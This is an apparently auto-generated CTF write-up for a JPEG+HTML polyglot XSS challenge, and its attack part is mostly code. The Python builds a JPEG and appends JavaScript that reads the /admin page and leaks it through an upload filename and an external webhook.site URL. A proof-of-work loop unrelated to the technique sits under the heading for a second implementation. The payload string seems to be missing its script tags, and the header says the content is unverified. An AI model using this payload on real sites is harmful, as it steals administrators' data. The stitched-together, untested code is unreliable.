# CTF Web - Client-Side Attacks - JPEG+HTML Polyglot XSS (EHAX 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-505C014D70453822`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#jpeghtml-polyglot-xss-ehax-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Metadata Meyham): File upload accepts JPEG, serves uploaded files with permissive MIME type. Admin bot visits reported files.

## Concept

Apply the documented JPEG+HTML Polyglot XSS (EHAX 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented JPEG+HTML Polyglot XSS (EHAX 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- (Metadata Meyham): File upload accepts JPEG, serves uploaded files with permissive MIME type. Admin bot visits reported files.
- JPEG+HTML Polyglot XSS (EHAX 2026)

## Tools

python, file

## Phases

### analysis: Recognize JPEG+HTML Polyglot XSS (EHAX 2026)

(Metadata Meyham): File upload accepts JPEG, serves uploaded files with permissive MIME type. Admin bot visits reported files.

### exploitation: JPEG+HTML Polyglot XSS (EHAX 2026)

Apply the documented jpeg+html polyglot xss (ehax 2026) technique with challenge-specific parameters and inspect the result.

```python
from PIL import Image
import io

# Create minimal valid JPEG
img = Image.new('RGB', (1,1), color='red')
buf = io.BytesIO()
img.save(buf, 'JPEG', quality=1)
jpeg_data = buf.getvalue()

# HTML payload appended after JPEG data
html_payload = '''

(async function(){
  // Fetch admin page content
  var r = await fetch("/admin");
  var t = await r.text();
  // Exfiltrate via self-upload (stays on same origin)
  var j = new Uint8Array([255,216,255,224,0,16,74,70,73,70,0,1,1,0,0,1,0,1,0,0,255,217]);
  var b = new Blob([j], {type:'image/jpeg'});
  var f = new FormData();
  f.append('file', b, 'FLAG_' + btoa(t).substring(0,100) + '.jpg');
  await fetch('/upload', {method:'POST', body:f});
  // Also try external webhook
  new Image().src = "https://webhook.site/YOUR_ID?d=" + encodeURIComponent(t.substring(0,500));
})();
'''

polyglot = jpeg_data + b'\n' + html_payload.encode()
# Upload as .html with image/jpeg content type
```

### analysis: JPEG+HTML Polyglot XSS (EHAX 2026) (implementation 2)

Apply the documented jpeg+html polyglot xss (ehax 2026) technique with challenge-specific parameters and inspect the result.

```python
import hashlib
nonce = 0
while True:
    h = hashlib.sha256((challenge + str(nonce)).encode()).hexdigest()
    if h.startswith('0' * difficulty):
        break
    nonce += 1
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#jpeghtml-polyglot-xss-ehax-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
